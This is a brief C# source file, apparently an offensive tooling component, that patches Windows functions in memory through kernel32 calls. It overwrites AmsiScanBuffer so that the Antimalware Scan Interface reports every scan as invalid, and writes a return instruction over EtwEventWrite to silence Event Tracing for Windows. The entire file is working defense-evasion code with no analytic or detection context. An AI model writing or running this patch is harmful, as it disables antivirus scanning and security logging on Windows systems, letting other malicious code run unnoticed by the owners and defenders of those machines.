using System;
using System.Runtime.InteropServices;

public static class CjPatch
{
    [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Ansi)]
    static extern IntPtr LoadLibrary(string n);
    [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Ansi)]
    static extern IntPtr GetProcAddress(IntPtr h, string n);
    [DllImport("kernel32", SetLastError = true)]
    static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint np, out uint op);
    [DllImport("kernel32", SetLastError = true)]
    static extern IntPtr GetModuleHandle(string n);

    static string Do(string dll, string fn, byte[] patch, bool mustLoad)
    {
        try
        {
            IntPtr lib = GetModuleHandle(dll);
            if (lib == IntPtr.Zero && mustLoad) lib = LoadLibrary(dll);
            if (lib == IntPtr.Zero) return dll + ":not-loaded";

            IntPtr p = GetProcAddress(lib, fn);
            if (p == IntPtr.Zero) return fn + ":not-found";

            uint old;
            if (!VirtualProtect(p, (UIntPtr)patch.Length, 0x40, out old))
                return fn + ":vp-fail";

            Marshal.Copy(patch, 0, p, patch.Length);
            return "ok";
        }
        catch (Exception ex) { return fn + ":" + ex.GetType().Name; }
    }

    public static string Amsi()
    {
        // mov eax, 0x80070057 (E_INVALIDARG) ; ret
        return Do("amsi.dll", "AmsiScanBuffer",
                  new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 }, true);
    }

    public static string Etw()
    {
        return Do("ntdll.dll", "EtwEventWrite", new byte[] { 0xC3 }, false);
    }
}
